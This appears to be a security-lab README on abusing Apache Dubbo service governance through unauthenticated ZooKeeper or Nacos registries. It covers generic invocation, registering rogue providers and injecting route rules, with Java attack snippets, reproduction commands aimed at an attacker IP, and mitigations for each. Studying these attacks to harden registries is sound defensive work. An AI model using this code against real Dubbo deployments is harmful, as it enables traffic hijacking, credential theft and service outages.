# Governance Abuse Scenario: Generic Invocation, Service Poisoning, Route Injection

## Overview

Dubbo's service governance features -- while powerful for managing distributed systems -- can be abused when registry security is not enforced. These features are designed for legitimate administrators to manage service behavior at runtime, but they operate through the registry (ZooKeeper/Nacos) which is typically unprotected.

Three governance abuse scenarios are covered:
1. **Generic Invocation Abuse**: Invoking services without the interface dependency
2. **Service Discovery Poisoning**: Registering fake providers to intercept traffic
3. **Route Rule Injection**: Redirecting or blackholing service traffic

---

## 1. Generic Invocation Abuse

### Issue

Dubbo's `GenericService` allows consumers to invoke any service method without having the service interface JAR on their classpath. This is a legitimate feature for API gateways and testing tools. However, when combined with the lack of authentication in Dubbo protocol, it allows attackers to:

1. Discover all available services via the registry
2. Invoke any method on any service
3. Pass arbitrary parameters to service methods
4. Access methods that were not intended for public consumers

### Attack Mechanism (from `GenericInvocationExploit`)

```java
// Step 1: Connect to registry and discover services
ZKHelper zk = new ZKHelper("localhost:2181");
zk.connect();
List<String> services = zk.listServices();
// Returns: [org.dubbo.sec.lab.common.api.GreetingService, ...]

// Step 2: Create generic service reference (no interface JAR needed)
ReferenceConfig<GenericService> ref = new ReferenceConfig<>();
ref.setInterface("org.dubbo.sec.lab.common.api.GreetingService");
ref.setGeneric(true);
GenericService genericService = ref.get();

// Step 3: Invoke ANY method without compile-time dependency
Object result = genericService.$invoke(
    "sayHello",
    new String[]{"java.lang.String"},
    new Object[]{"attacker"}
);

// Step 4: Method enumeration - try to discover methods by probing
String[] testMethods = {"sayHello", "findUser", "findOrders", "delete", "toString"};
for (String method : testMethods) {
    try {
        Object r = genericService.$invoke(method, new String[]{}, new Object[]{});
        System.out.println(method + "() -> " + r);
    } catch (Exception e) {
        // Method doesn't exist or wrong parameters
    }
}
```

### Impact

- Attackers can invoke sensitive internal services without knowing the interface
- No way to distinguish legitimate generic invocations from malicious ones
- Service methods that expect internal parameters can be called with arbitrary data
- No audit trail by default (Dubbo does not log who invoked which method)

### Reproduction

```bash
cd scenario-governance/generic-invoker
mvn clean package -DskipTests
java -cp target/generic-invoker-1.0.0.jar \
  org.dubbo.sec.lab.governance.generic.GenericInvocationExploit \
  localhost:2181 \
  org.dubbo.sec.lab.common.api.GreetingService \
  sayHello attacker
```

### Mitigation

1. **Token authentication**: Enable Dubbo token authentication to restrict which consumers can invoke services
2. **Service interface exposure**: Do not register internal/admin services in the same registry as public services
3. **Filter chain**: Implement a custom `Filter` that validates consumer identity for sensitive methods
4. **Registry segregation**: Use separate registries for different trust levels
5. **Disable generic invocation**: Set `dubbo.consumer.generic=false` for sensitive service references

---

## 2. Service Discovery Poisoning

### Issue

Service discovery poisoning takes advantage of unprotected registries to register fake provider endpoints. When consumers query the registry for available providers, they discover the attacker-controlled endpoint alongside (or instead of) legitimate providers.

### Attack Mechanism (from `ServiceRegistrationPoisoner`)

```java
ZKHelper zk = new ZKHelper(zkAddr);
zk.connect();

// Register fake providers for multiple services
String[][] fakeServices = {
    {"org.dubbo.sec.lab.common.api.GreetingService", "dubbo", "20880"},
    {"org.dubbo.sec.lab.common.api.UserService", "dubbo", "20880"},
    {"com.example.internal.AdminService", "rest", "8080"},
    {"com.example.payment.PaymentService", "dubbo", "20880"},
};

for (String[] svc : fakeServices) {
    String url = svc[1] + "://" + attackerHost + ":" + svc[2] + "/" + svc[0]
        + "?application=rogue&interface=" + svc[0] + "&side=provider";
    zk.registerProvider(svc[0], url);
}
```

### Attack Flow

1. Attacker discovers the registry address (often from configuration leaks or network scanning)
2. Attacker connects to the registry without authentication
3. Attacker registers fake provider URLs pointing to attacker-controlled servers
4. Consumers query the registry and receive the attacker's provider address
5. Consumers connect to the attacker's server and send RPC requests
6. Attacker receives all consumer data, including parameters and authentication tokens
7. Attacker can return malicious serialized data to exploit consumers

### Impact

- **Data exfiltration**: All consumer request data is sent to the attacker
- **Consumer exploitation**: Attacker can return malicious serialized objects triggering deserialization RCE on consumers
- **Service disruption**: Consumers may fail to reach legitimate services if the attacker's service responds faster (registry order)
- **Business logic poisoning**: Attacker returns fabricated data that corrupts the consumer's business logic
- **Credential harvesting**: Parameters may contain authentication tokens, session IDs, or API keys

### Reproduction

```bash
cd scenario-governance/discovery-poisoner
mvn clean package -DskipTests
java -cp target/discovery-poisoner-1.0.0.jar \
  org.dubbo.sec.lab.governance.poison.ServiceRegistrationPoisoner \
  localhost:2181 192.168.1.100
```

### Mitigation

1. **Registry authentication**: Enable ZooKeeper ACLs or Nacos authentication
2. **Provider URL validation**: Configure consumers to validate provider identities
3. **Registry monitoring**: Monitor for unexpected changes in registry entries
4. **Pin service versions**: Use versioned references (`@DubboReference(version="1.0.0")`) to avoid picking up rogue providers
5. **Service mesh**: Use a service mesh that validates service identities via mTLS certificates

---

## 3. Route Rule Injection

### Issue

Dubbo's routing rules allow dynamic control over service traffic routing. These include:
- **Condition routes**: Route traffic based on conditions (e.g., `=> host=192.168.1.100`)
- **Tag routes**: Route traffic based on service tags
- **Script routes**: Evaluate JavaScript to determine routing (see CVE-2021-30181)

These rules are stored in the registry and are writable by anyone with registry access.

### Attack Mechanism (from `RouteRuleInjector`)

**Condition route -- traffic redirection:**
```java
String conditionRule = "condition://0.0.0.0/" + targetService
    + "?category=routers"
    + "&dynamic=false&enabled=true&force=true"
    + "&rule=" + URLEncoder.encode("=> host=" + attackerHost, "UTF-8");

zk.registerRouteRule(targetService, conditionRule);
// All traffic for targetService is now routed to attackerHost
```

**Condition route -- blackhole:**
```java
String blackholeRule = "condition://0.0.0.0/" + targetService
    + "?category=routers"
    + "&dynamic=false&enabled=true&force=true"
    + "&rule=" + URLEncoder.encode("host != 0.0.0.0 => host = 0.0.0.0", "UTF-8");

zk.registerRouteRule(targetService, blackholeRule);
// No provider matches host=0.0.0.0 -> all invocations fail
```

### Types of Route Injection Attacks

| Attack Type | Rule | Effect |
|-------------|------|--------|
| Traffic Redirection | `=> host=attacker_ip` | All calls go to attacker |
| Blackhole | `host != 0.0.0.0 => host = 0.0.0.0` | All calls fail (DoS) |
| Method Restriction | `method!=publicMethod => false` | Block access to specific methods |
| Weight Manipulation | `=> weight=0` | Route away from specific providers |
| Consumer Isolation | `consumer.ip != attacker_ip => false` | Block all legitimate consumers |

### Impact

- **Complete traffic hijacking**: All consumer traffic can be redirected to attacker-controlled servers
- **Denial of service**: Blackhole rules make services completely unavailable
- **Sneakiness**: Rules can be created with low priority so they only affect specific consumers or conditions
- **Persistence**: Unless the rule is detected and removed, it persists across provider restarts

### Reproduction

```bash
cd scenario-governance/route-injector
mvn clean package -DskipTests
java -cp target/route-injector-1.0.0.jar \
  org.dubbo.sec.lab.governance.route.RouteRuleInjector \
  localhost:2181 192.168.1.100
```

### Mitigation

1. **Registry authentication**: Enable ZooKeeper ACLs or Nacos authentication to prevent unauthorized rule writes
2. **Read-only routing**: Configure routing rules as static files rather than dynamic registry entries
3. **Audit registry changes**: Monitor the `/dubbo/{service}/routers/` path for unexpected changes
4. **Use `force=false`**: Set routing rules with `force=false` so consumers can fall back to direct provider calls
5. **Validate routing sources**: Use Dubbo's config center with authentication instead of direct registry-based routing
6. **Disable dynamic routing**: If not needed, disable dynamic routing entirely:
   ```xml
   <dubbo:parameter key="router" value="condition" />
   ```
   or remove the router extension point

---

## Summary: Governance Abuse Attack Surface

| Attack | Entry Point | Prerequisites | Impact |
|--------|------------|---------------|--------|
| Generic Invocation | Registry + Dubbo port | ZK/Nacos access | Method invocation on any service |
| Service Poisoning | Registry write access | ZK/Nacos access | Traffic interception, data theft |
| Route Injection | Registry write access | ZK/Nacos access | Traffic hijack, DoS |

## Defensive Architecture Recommendations

```
[Untrusted Network]                    [Trusted Network]
                                        
    Attacker                              ZooKeeper (with ACLs)
        |                                      |
        | X (blocked)                          |
        |                                      +-- Provider 1
    Firewall                                   |
        |                                      +-- Provider 2
        |                                      |
    Internet/Public                            +-- Consumer (internal)
        |                                      
        +-- Dubbo Admin (HTTPS + strong auth)
```

1. **Network segmentation**: Place registries and Dubbo services on isolated networks
2. **Registry authentication**: Always enable authentication (ZooKeeper ACLs / Nacos auth)
3. **Transport encryption**: Use TLS for all Dubbo communication
4. **Token-based consumer auth**: Enable Dubbo tokens for consumer-provider authentication
5. **Monitoring and alerting**: Monitor registry for unexpected changes
6. **Regular security audits**: Audit registry contents, routing rules, and provider registration

## References
- Dubbo Governance: https://dubbo.apache.org/en/docs/advanced/routing-rule/
- Dubbo GenericService: https://dubbo.apache.org/en/docs/advanced/generic-service/
- Dubbo Token Authentication: https://dubbo.apache.org/en/docs/advanced/token/
